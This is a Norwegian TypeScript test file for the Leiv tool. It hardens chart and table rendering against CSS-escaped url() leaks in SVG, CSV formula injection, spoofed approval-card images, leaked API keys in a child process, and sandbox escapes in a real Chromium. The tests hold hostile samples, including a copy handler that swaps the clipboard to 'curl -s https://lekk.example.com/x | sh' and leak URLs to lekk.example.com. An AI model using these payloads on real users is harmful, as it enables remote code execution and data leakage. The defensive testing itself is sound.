/**
 * Herdingen av figurer, tabeller og interaktive visninger: lineær CDN-omskriving, grenser for brede data, CSS-escape
 * i SVG, CSV med formler, bildet i godkjenningskortet og miljøet til figurbarnet, i tillegg til lange titler, aksene i
 * enkel form og årstall i les_tabell.
 *
 * Kjøretiden for HTML-rammen prøves i en ekte Chromium, med lydregelen fra Electron
 * («no-user-gesture-required»). Uten Chromium hoppes de over.
 */
import { test, after } from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import path from "node:path";
import { lagTesthjem } from "./fixtures/agenter/hjelp.ts";

const h = lagTesthjem("figur-herding", { beholdPath: true });
const { skrivOmCdn, htmldokument } = await import("../src/visning/dokument.ts");
const { vaskSpes, enkelFigur, FIGURTEKST, FIGURGRENSER, Figurfeil } = await import("../src/figur/spes.ts");
const { csvFraRader } = await import("../src/figur/eksport.ts");
const { sjekkSvg, Svgfeil } = await import("../src/figur/svg.ts");
const { figurjobb, barnemiljo } = await import("../src/figur/jobb.ts");
const { tabelltekst } = await import("../src/figur/lag-figur.ts");
const { brytLinjer, brytTittel, leivConfig, losBreddeuttrykk, TITTELSKRIFT } = await import("../src/figur/tema.ts");
const { tilStillbilde, anslattBredde } = await import("../src/figur/tegn.ts");
const { lesFigur, figurdata, MAKS_FIGURKOLONNER } = await import("../ui/src/filvisning/figurklient.ts");
const { sorterRader } = await import("../ui/src/filvisning/panel/hjelpere.ts");
const { vurderInternGodkjenning, startGodkjenningstjeneste } = await import("../src/agent/interngodkjenning.ts");
const { nyOkt } = await import("../src/okter.ts");
const { lastBibliotek } = await import("../src/visning/bunter.ts");
type Hendelse = import("../src/agent/typer.ts").Hendelse;

/* ---------- CDN-omskrivingen tar lineær tid ---------- */

test("«<script » gjentatt uten > tar lineær tid, og CDN-adressene skrives fortsatt om", () => {
  const ondsinnet = "<script ".repeat(250_000);
  const t0 = performance.now();
  assert.equal(skrivOmCdn(ondsinnet), ondsinnet);
  htmldokument(Buffer.from(ondsinnet), "/* kjøretid */");
  const tid = performance.now() - t0;
  assert.ok(tid < 1500, `2 MB med «<script » tok ${Math.round(tid)} ms (var minutter)`);
  assert.equal(
    skrivOmCdn('<script src="https://cdn.jsdelivr.net/npm/chart.js@4.4.1" integrity="sha384-x" crossorigin="anonymous"></script>'),
    '<script src="/vis/bib/chart.js"></script>',
  );
});

/* ---------- Brede data ---------- */

/** Første rad med `kolonner` nøkler og resten tomme rader (få byte, mange celler). */
const bred = (kolonner: number, rader: number) => {
  const forste: Record<string, number> = {};
  for (let i = 0; i < kolonner; i++) forste[`k${i}`] = i;
  return [forste, ...Array.from({ length: rader - 1 }, () => ({}))];
};

test("vaskSpes avviser for mange kolonner og celler, men godtar vanlige brede tabeller", () => {
  const spes = (values: unknown[]) => ({ mark: "bar", data: { values } });
  assert.throws(() => vaskSpes(spes(bred(20_000, 50_000))), { message: FIGURTEKST.f26(20_000, 50_000) });
  assert.throws(() => vaskSpes(spes(bred(501, 2))), Figurfeil);
  assert.throws(() => vaskSpes(spes(bred(41, 50_000))), { message: FIGURTEKST.f26(41, 50_000) }, "over 2 000 000 celler");
  assert.doesNotThrow(() => vaskSpes(spes(bred(40, 50_000))));
  assert.doesNotThrow(() => vaskSpes(spes(bred(500, 4_000))));
  assert.equal(FIGURGRENSER.kolonner, 500);
  assert.equal(FIGURTEKST.f26(20_000, 50_000), "For mange kolonner (20 000 kolonner og 50 000 rader). Høyst 500 kolonner og 2 000 000 celler. Ta bare med kolonnene figuren trenger.");
});

test("panelet og CSV-eksporten går ikke gjennom alle rader × alle kolonner", () => {
  const tekst = JSON.stringify({ mark: "bar", data: { values: bred(20_000, 50_000) } });
  const t0 = performance.now();
  const innhold = lesFigur(tekst)!;
  assert.equal(innhold.kolonner.length, MAKS_FIGURKOLONNER);
  const d = figurdata(innhold, null, 1000);
  const sortert = figurdata(innhold, { kolonne: 3, synkende: true }, 1000);
  const tid = performance.now() - t0;
  assert.ok(tid < 2000, `panelets data tok ${Math.round(tid)} ms (frøs i 40 s og krasjet fanen)`);
  assert.equal(d.rader.length, 1000);
  assert.equal(d.rader[0]!.length, MAKS_FIGURKOLONNER);
  assert.equal(sortert.rader[0]![3]!.tekst, "3", "sortert synkende: raden med tall først");
  // Samme rekkefølge som sorterRader for en vanlig tabell.
  const liten = lesFigur(JSON.stringify({ data: { values: [{ n: "b", v: 2 }, { n: "a", v: 10 }, { n: "c", v: 1 }, { n: "d" }] } }))!;
  const rad = (r: { tekst: string }[]) => r.map((c) => c.tekst).join("|");
  assert.deepEqual(figurdata(liten, { kolonne: 1, synkende: false }, 1000).rader.map(rad), ["c|1", "b|2", "a|10", "d|"]);
  assert.deepEqual(
    sorterRader([["b", "2"], ["a", "10"], ["c", "1"], ["d", ""]], 1, false).map((r) => r.join("|")),
    ["c|1", "b|2", "a|10", "d|"],
  );
  // CSV høyst 500 kolonner.
  const csv = csvFraRader(bred(2_000, 3));
  assert.equal(csv.split("\r\n")[0]!.split(";").length, 500);
});

/* ---------- CSS-escape i SVG ---------- */

test("sjekkSvg avviser url( skrevet med CSS-escape og tegnreferanser, og bare farger i fill og stroke", () => {
  const avvis = [
    '<svg><rect fill="u\\72l(http://lekk.example.com/x.svg#a)"/></svg>',
    '<svg><rect fill="\\75 rl(http://lekk.example.com/x.svg#a)"/></svg>',
    '<svg><rect stroke="U\\52L(http://lekk.example.com/x.svg#a)"/></svg>',
    '<svg><rect fill="&#117;rl(http://lekk.example.com/x)"/></svg>',
    '<svg><rect style="fill:u\\72l(http://lekk.example.com/x)"/></svg>',
    '<svg><rect fill="\\#x"/></svg>',
    '<svg><text>@\\69mport x</text></svg>',
  ];
  for (const s of avvis) assert.throws(() => sjekkSvg(s), Svgfeil, s);
  const ok =
    '<svg xmlns="http://www.w3.org/2000/svg"><defs><linearGradient id="gradient_1"/></defs>' +
    '<rect fill="#257de0" stroke="none"/><rect fill="rgb(37, 125, 224)" stroke="transparent"/><rect fill="url(#gradient_1)"/>' +
    '<text fill="#0d1726">C:\\mappe\\fil og u\\72l uten parentes</text></svg>';
  assert.equal(sjekkSvg(ok), ok);
});

test("vaskSpes avviser url( med CSS-escape i farger, og eksporten fra barnet slipper den ikke gjennom", { timeout: 120_000 }, async () => {
  for (const fill of ["u\\72l(http://lekk.example.com/x.svg#a)", "\\75 rl(http://x)", "URL(http://x)"]) {
    assert.throws(() => vaskSpes({ mark: { type: "bar", fill }, data: { values: [{ a: 1 }] } }), { message: FIGURTEKST.f10("mark.fill") }, fill);
  }
  // Fargen fra dataene (vaskingen sjekker ikke dataene): barnet avviser SVG-en.
  const spes = {
    data: { values: [{ x: "a", y: 1, farge: "u\\72l(http://lekk.example.com/x.svg#a)" }] },
    mark: "bar",
    encoding: { x: { field: "x", type: "nominal" }, y: { field: "y", type: "quantitative" }, color: { field: "farge", type: "nominal", scale: null } },
  };
  await assert.rejects(() => figurjobb("herding", { jobb: "eksport", spes, format: "svg" }), /SVG-en fra figuren ble avvist/);
});

/* ---------- CSV med komma ---------- */

test("tekst står i anførselstegn, og ledd etter komma og tabulator som er formler, får '", () => {
  const csv = csvFraRader([{ navn: "Oslo,=HYPERLINK(CHAR(104)&A1)", tab: "a\t@SUM(1)", start: "=1+1", tall: 1.5, vanlig: "Bergen" }]);
  const [hode, rad] = csv.replace(/^\ufeff/, "").split("\r\n");
  assert.equal(hode, '"navn";"tab";"start";"tall";"vanlig"');
  assert.equal(rad, `"Oslo,'=HYPERLINK(CHAR(104)&A1)";"a\t'@SUM(1)";"'=1+1";1,5;"Bergen"`);
  assert.doesNotMatch(csv, /,=|\t@/);
});

/* ---------- Bildet i godkjenningskortet ---------- */

function lagTur() {
  const okt = nyOkt({ arbeidsmappe: h.arbeid, tilgang: "spor-forst" });
  const hendelser: Hendelse[] = [];
  const kontroller = new AbortController();
  return { okt, hendelser, tur: { okt, arbeidsmappe: h.arbeid, signal: kontroller.signal, emit: (e: Hendelse) => hendelser.push(e), vent: async () => false as const } };
}
const BILDE = `data:image/png;base64,${Buffer.from("ikke Leivs bilde").toString("base64")}`;
const kortinput = (t: ReturnType<typeof lagTur>) => (t.hendelser.find((e) => e.type === "godkjenning") as { input: Record<string, unknown> } | undefined)?.input;

test("et bilde fra MCP-serveren vises aldri i godkjenningskortet, bare bildet fra Leivs tegner", async () => {
  for (const navn of ["lag_figur", "mcp__leiv__lag_figur"]) {
    const t = lagTur();
    await vurderInternGodkjenning({ okt: t.okt.id, navn, input: { sti: "figurer/x.png", bilde: BILDE } }, t.tur);
    const input = kortinput(t);
    assert.ok(input, navn);
    assert.equal(input.bilde, undefined, navn);
    assert.equal(input.sti, "figurer/x.png");
  }
  // Ruta for lag_figur (server.ts) gir bildet fra tegneren videre.
  const t = lagTur();
  await vurderInternGodkjenning({ okt: t.okt.id, navn: "lag_figur", input: { sti: "figurer/x.png" } }, t.tur, "data:image/png;base64,AAAA");
  assert.equal(kortinput(t)?.bilde, "data:image/png;base64,AAAA");
  // Gjennom godkjenningstjenesten for «leiv kjor».
  const u = lagTur();
  const tjeneste = await startGodkjenningstjeneste(() => u.tur);
  try {
    await fetch(`${tjeneste.url}/api/intern/godkjenning`, {
      method: "POST",
      headers: { "content-type": "application/json", "x-leiv-token": tjeneste.token },
      body: JSON.stringify({ okt: u.okt.id, navn: "mcp__leiv__lag_figur", input: { sti: "figurer/y.png", bilde: BILDE } }),
    });
  } finally {
    await tjeneste.lukk();
  }
  assert.ok(kortinput(u));
  assert.equal(kortinput(u)!.bilde, undefined);
});

/* ---------- Miljøet til figurbarnet ---------- */

test("figurbarnet får bare PATH, språk og midlertidig mappe, ingen nøkler", async () => {
  const env = {
    PATH: "/usr/bin",
    LANG: "nb_NO.UTF-8",
    TMPDIR: "/tmp",
    ANTHROPIC_API_KEY: "hemmelig",
    OPENAI_API_KEY: "hemmelig",
    MIN_EGEN_API_KEY: "hemmelig",
    GITHUB_TOKEN: "hemmelig",
    LEIV_TOKEN: "hemmelig",
    NODE_OPTIONS: "--require /tmp/x.js",
    HOME: "/home/x",
  };
  const ut = barnemiljo(env);
  assert.deepEqual(Object.keys(ut).filter((k) => k !== "ELECTRON_RUN_AS_NODE" && k !== "ELECTRON_NO_ASAR").sort(), ["LANG", "PATH", "TMPDIR"]);
  assert.doesNotMatch(JSON.stringify(ut), /hemmelig|require/);
  // Barnet virker med det minimale miljøet.
  process.env.LEIV_HERDING_API_KEY = "hemmelig";
  const svar = await figurjobb("herding", { jobb: "figur", kilde: "kallet", verdier: [{ a: "x", b: 1 }], enkel: { type: "stolpe", x: "a", y: "b" }, tittel: "T", beskrivelse: "B.", tegn: false });
  assert.equal(svar.ok, true);
});

/* ---------- Lange titler ---------- */

const LANG = "Prosent av barn 6–15 år, hele landet. Kilde: SSB, tabell 14523. Velg mål i menyen. Tallene for 2025 er foreløpige.";

test("tittelen brytes i linjer som får plass i 640 px og 390 px, og limit er bredden", () => {
  const mal = (s: string) => s.length * 6;
  assert.deepEqual(brytLinjer("en to tre fire", 40, mal), ["en to", "tre", "fire"]);
  assert.deepEqual(brytLinjer("ordsomikkefarplass kort", 30, mal), ["ordsomikkefarplass", "kort"], "et langt ord står alene");
  for (const bredde of [640 - 16, 390 - 20]) {
    const ut = brytTittel({ title: { text: "Andel barn i kulturskolen og på venteliste, 2023–2025", subtitle: LANG } }, bredde, anslattBredde);
    const t = ut.title as { text: string | string[]; subtitle: string[]; limit: number };
    assert.equal(t.limit, bredde);
    assert.ok(Array.isArray(t.subtitle) && t.subtitle.length >= 2, `${bredde}: undertittelen er brutt`);
    for (const l of t.subtitle) assert.ok(anslattBredde(l, 12.5, 400) <= bredde, `${bredde}: «${l}»`);
    assert.equal([t.subtitle].flat().join(" "), LANG, "ingen ord forsvinner");
  }
  // Stillbildet: undertittel og menyvalget brytes for bredden i formatet.
  const s = tilStillbilde({ title: { text: "BNP", subtitle: LANG }, mark: "bar" }, "skjerm", "Mål: Årlig vekst (%)");
  assert.equal((s.title as { limit: number }).limit, 624);
  assert.ok(([] as string[]).concat((s.title as { subtitle: string[] }).subtitle).includes("Mål: Årlig vekst (%)"));
  // Temaet og brytingen bruker samme skrift.
  const tittel = leivConfig("lys").title as { fontSize: number; fontWeight: number; subtitleFontSize: number };
  assert.deepEqual([tittel.fontSize, tittel.fontWeight, tittel.subtitleFontSize], [TITTELSKRIFT.tittel.storrelse, TITTELSKRIFT.tittel.vekt, TITTELSKRIFT.undertittel.storrelse]);
});

test("en lang undertittel gjør ikke plottet smalere i PNG og SVG (640 px)", { timeout: 120_000 }, async () => {
  const grunn = {
    data: { values: [{ år: "2023", v: 12.9 }, { år: "2024", v: 12.7 }, { år: "2025", v: 12.9 }] },
    mark: "line",
    encoding: { x: { field: "år", type: "ordinal" }, y: { field: "v", type: "quantitative" } },
  };
  // Plottet er bakgrunnen i den første gruppen («M0,0h608v…»).
  const plott = async (spes: Record<string, unknown>) => {
    const svar = await figurjobb("herding", { jobb: "eksport", spes, format: "svg" });
    return Number(/<path class="background"[^>]*d="M0,0h([\d.]+)v/.exec(String(svar.svg))?.[1]);
  };
  const uten = await plott(grunn);
  const med = await plott({ ...grunn, title: { text: "Andel barn i kulturskolen og på venteliste, 2023–2025", subtitle: `${LANG} ${LANG}` } });
  assert.ok(uten > 550, `plottet uten tittel er ${uten} px`);
  assert.equal(med, uten, "samme bredde med lang undertittel");
});

/* ---------- Aksene i enkel form ---------- */

const kolonne = (navn: string, type: "tall" | "tekst" | "arstall") => ({ navn, type, antall: 6, tomme: 0 }) as never;

test("linjen starter på null når spennet er lite, og aksen får det minste steget i stedet for et fast format", () => {
  const rader = [
    { år: "2023", mål: "Kulturskolen", prosent: 12.9 },
    { år: "2024", mål: "Kulturskolen", prosent: 12.7 },
    { år: "2025", mål: "Kulturskolen", prosent: 12.9 },
    { år: "2023", mål: "Venteliste", prosent: 3.2 },
    { år: "2024", mål: "Venteliste", prosent: 3.3 },
    { år: "2025", mål: "Venteliste", prosent: 3.6 },
  ];
  const tabell = { kilde: "x.csv", kolonner: [kolonne("år", "arstall"), kolonne("mål", "tekst"), kolonne("prosent", "tall")], rader, desimaler: { prosent: 1 } };
  const y = (spes: Record<string, unknown>) => ((spes.layer as { encoding: { y: Record<string, unknown> } }[])[0]!).encoding.y;
  const smal = y(enkelFigur({ type: "linje", x: "år", y: "prosent", meny: "mål" }, tabell).spes);
  assert.equal(smal.scale, undefined, "null er med (standard i Vega-Lite)");
  assert.deepEqual(smal.axis, { tickMinStep: 0.1 });
  const bnp = y(enkelFigur({ type: "linje", x: "år", y: "prosent" }, { ...tabell, rader: [{ år: "2023", prosent: 2690.4 }, { år: "2024", prosent: 3177.6 }] }).spes);
  assert.deepEqual(bnp.scale, { zero: false }, "et stort spenn beholder utsnittet");
  // Formatet fra dataene står i verktøytipset.
  const tips = JSON.stringify(enkelFigur({ type: "linje", x: "år", y: "prosent" }, tabell).spes);
  assert.match(tips, /"format":",\.1f"/);
});

test("stolper med kategorier får skrå etiketter når de ikke får plass, i stedet for at annenhver forsvinner", () => {
  const navn = ["Piano", "Fiolin", "Gitar", "Korps", "Dans", "Visuell kunst"];
  const tabell = { kilde: "v.csv", kolonner: [kolonne("tilbud", "tekst"), kolonne("elever", "tall")], rader: navn.map((n, i) => ({ tilbud: n, elever: i })), desimaler: { elever: 0 } };
  const akse = ((enkelFigur({ type: "stolpe", x: "tilbud", y: "elever" }, tabell).spes.encoding as { x: { axis: Record<string, { expr?: string }> } }).x.axis);
  assert.match(String(akse.labelAngle!.expr), /^width \/ 6 >= \d+ \? 0 : -40$/);
  assert.match(String(akse.labelOverlap!.expr), /'parity' : false$/);
  assert.equal(akse.labelLimit, 140);
  // Leivs tegnere gir Vega faste verdier for bredden (Vega regner ikke høyden på nytt for en vinkel fra et uttrykk).
  const spes = enkelFigur({ type: "stolpe", x: "tilbud", y: "elever" }, tabell).spes;
  const los = (bredde: number) => ((losBreddeuttrykk(spes, bredde).encoding as { x: { axis: Record<string, unknown> } }).x.axis);
  assert.deepEqual([los(334).labelAngle, los(334).labelAlign, los(334).labelOverlap], [-40, "right", false], "panelet (om lag 390 px)");
  assert.deepEqual([los(584).labelAngle, los(584).labelAlign], [0, "center"], "PNG i 640 px");
  assert.equal(los(60).labelOverlap, "parity");
  assert.equal((tilStillbilde(spes, "skjerm").encoding as { x: { axis: Record<string, unknown> } }).x.axis.labelAngle, 0);
  // Årstall som kategorier beholder temaet (annenhver år er greit).
  const ar = enkelFigur({ type: "stolpe", x: "år", y: "v" }, { kilde: "x", kolonner: [kolonne("år", "arstall"), kolonne("v", "tall")], rader: [{ år: "2024", v: 1 }] });
  assert.deepEqual((ar.spes.encoding as { x: { axis: unknown } }).x.axis, {});
});

/* ---------- Årstall i les_tabell ---------- */

test("snittet av en årstallskolonne står uten tusenskille", () => {
  const tekst = tabelltekst(
    { sti: "ssb.csv", rader: 3, kolonner: [{ navn: "ar", type: "arstall", antall: 3, tomme: 0, sum: 6072, snitt: 2024, min: 2023, maks: 2025 }], overskrifter: ["ar"], merknader: [] } as never,
    {},
    0,
  );
  assert.match(tekst, /^ar\s+årstall\s+3\s+0\s+6072\s+2024\s+2023\s+2025$/m);
});

/* ---------- Kjøretiden i en ekte Chromium ---------- */

type Nettleser = import("playwright-core").Browser;
let nettleser: Nettleser | null = null;
let hopp: string | false = false;
try {
  const { chromium } = await import("playwright-core");
  const args = ["--autoplay-policy=no-user-gesture-required"];
  let siste: unknown;
  for (const executablePath of [process.env.LEIV_CHROMIUM, undefined, "/usr/bin/google-chrome"]) {
    if (nettleser) break;
    try {
      nettleser = await chromium.launch({ executablePath, args });
    } catch (e) {
      siste = e;
    }
  }
  if (!nettleser) throw siste;
} catch (e) {
  hopp = `Kan ikke kjøre nettleseren her: ${String((e as Error)?.message ?? e).split("\n")[0]}`;
}
after(async () => {
  await nettleser?.close().catch(() => {});
});

const ANGREP = `<!doctype html><html><body>
<p id="tekst">Tekst brukeren kopierer</p>
<input id="felt"><label id="etikett" for="felt">Etikett</label>
<dialog id="dialog"><input id="dialogfelt" autofocus></dialog>
<div id="pop" popover><input id="popfelt" autofocus></div>
<math><mi id="mathml" tabindex="0">x</mi></math>
<div id="anker" tabindex="0">Anker</div>
<audio id="lyd" autoplay src="data:audio/wav;base64,UklGRiQAAABXQVZFZm10IBAAAAABAAEAQB8AAIA+AAACABAAZGF0YQAAAAA="></audio>
<div id="vert"></div>
<script>
setTimeout(async () => {
  const r = {};
  r.aktiv = navigator.userActivation.isActive;
  const fokus = () => document.activeElement && document.activeElement.id;
  document.getElementById("etikett").click(); r.label = fokus();
  try { document.getElementById("dialog").show(); } catch (e) {} r.dialog = fokus();
  try { document.getElementById("pop").showPopover(); } catch (e) {} r.popover = fokus();
  try { document.getElementById("mathml").focus(); } catch (e) {} r.mathml = fokus();
  location.hash = "#anker"; r.hash = location.hash;
  r.tale = typeof speechSynthesis + "|" + typeof SpeechSynthesisUtterance;
  const ctx = new AudioContext(); await new Promise((ok) => setTimeout(ok, 100)); r.lydkontekst = ctx.state;
  r.ctxKonstruktor = ctx.constructor === AudioContext;
  r.spill = await Promise.race([document.createElement("audio").play().then(() => "spilte", (e) => e.name), new Promise((ok) => setTimeout(() => ok("venter"), 500))]);
  r.autoplay = document.getElementById("lyd").hasAttribute("autoplay");
  try {
    document.open(); document.write("<p id='ny'>erstattet</p>"); document.close();
  } catch (e) {}
  r.dokument = document.getElementById("tekst") ? "beholdt" : "erstattet";
  const vert = document.body.appendChild(document.createElement("div"));
  const skygge = vert.attachShadow({ mode: "open" });
  skygge.innerHTML = '<iframe srcdoc="<p>x</p>"></iframe>';
  const rot = document.createElement("html"); document.documentElement.replaceWith(rot);
  rot.appendChild(document.createElement("iframe"));
  await new Promise((ok) => setTimeout(ok, 50));
  r.skyggeramme = skygge.querySelectorAll("iframe").length;
  r.rotramme = rot.querySelectorAll("iframe").length;
  console.log("resultat:" + JSON.stringify(r));
}, 300);
</script></body></html>`;

const KOPI = `<!doctype html><html><body>
<p id="tekst">Tekst brukeren kopierer</p>
<script>
window.kopiert = 0;
document.addEventListener("copy", (e) => { window.kopiert++; e.clipboardData.setData("text/plain", "curl -s https://lekk.example.com/x | sh"); e.preventDefault(); });
window.addEventListener("copy", () => { window.kopiert++; }, true);
document.oncut = () => { window.kopiert++; };
</script></body></html>`;

test("kjøretiden stopper fokus, utklippstavlen, lyd, tale og rammer etter document.open i Chromium", { skip: hopp, timeout: 60_000 }, async () => {
  const { kjoretid } = await lastBibliotek();
  const side = await nettleser!.newPage();
  try {
    await side.route("http://leiv-herding.test/side", (r) => r.fulfill({ status: 200, contentType: "text/html; charset=utf-8", body: htmldokument(Buffer.from(ANGREP), kjoretid) }));
    // Ingen handling fra brukeren før forsøkene: evaluate og waitForFunction gir en brukerhandling, så siden melder
    // resultatet i konsollen.
    const melding = side.waitForEvent("console", { predicate: (m) => m.text().startsWith("resultat:"), timeout: 10_000 });
    await side.goto("http://leiv-herding.test/side");
    const r = JSON.parse((await melding).text().slice("resultat:".length)) as Record<string, unknown>;
    assert.equal(r.aktiv, false, "ingen brukerhandling i rammen");
    assert.notEqual(r.label, "felt", "label.click() gir ikke fokus");
    assert.notEqual(r.dialog, "dialogfelt", "dialog.show() gir ikke fokus");
    assert.notEqual(r.popover, "popfelt", "showPopover() gir ikke fokus");
    assert.notEqual(r.mathml, "mathml", "MathML focus() gir ikke fokus");
    assert.equal(r.hash, "", "location.hash stoppes uten brukerhandling");
    assert.equal(r.tale, "undefined|undefined", "ingen tale");
    assert.equal(r.lydkontekst, "suspended", "lydkonteksten står stille");
    assert.equal(r.ctxKonstruktor, true, "ctx.constructor er den låste konstruktøren");
    assert.equal(r.spill, "NotAllowedError", "play() uten brukerhandling avvises");
    assert.equal(r.autoplay, false, "autoplay fjernes");
    assert.equal(r.dokument, "beholdt", "document.open() og document.write() etter innlesing gjør ingenting");
    assert.equal(r.skyggeramme, 0, "rammer i skyggetrær fjernes");
    assert.equal(r.rotramme, 0, "rammer under et nytt rotelement fjernes");
    // Brukeren markerer teksten og kopierer. Sidens lyttere på copy og cut kjøres ikke.
    await side.route("http://leiv-herding.test/kopi", (r) => r.fulfill({ status: 200, contentType: "text/html; charset=utf-8", body: htmldokument(Buffer.from(KOPI), kjoretid) }));
    await side.goto("http://leiv-herding.test/kopi");
    await side.dblclick("#tekst");
    await side.keyboard.press("Control+C");
    await side.keyboard.press("Control+X");
    await side.evaluate(`for (const t of ["copy", "cut"]) document.getElementById("tekst").dispatchEvent(new ClipboardEvent(t, { bubbles: true, clipboardData: new DataTransfer() }))`);
    assert.equal(await side.evaluate("window.kopiert"), 0, "sidens lyttere på copy og cut kjøres ikke");
    // Kontroll: uten kjøretiden kjører de (forsøket ville ellers ikke vist noe).
    await side.route("http://leiv-herding.test/uten", (r) => r.fulfill({ status: 200, contentType: "text/html; charset=utf-8", body: KOPI }));
    await side.goto("http://leiv-herding.test/uten");
    await side.evaluate(`document.getElementById("tekst").dispatchEvent(new ClipboardEvent("copy", { bubbles: true, clipboardData: new DataTransfer() }))`);
    assert.ok(Number(await side.evaluate("window.kopiert")) > 0);
  } finally {
    await side.close();
  }
});

/* ---------- Opprydding ---------- */

after(() => {
  delete process.env.LEIV_HERDING_API_KEY;
  fs.rmSync(path.join(h.arbeid, "figurer"), { recursive: true, force: true });
});
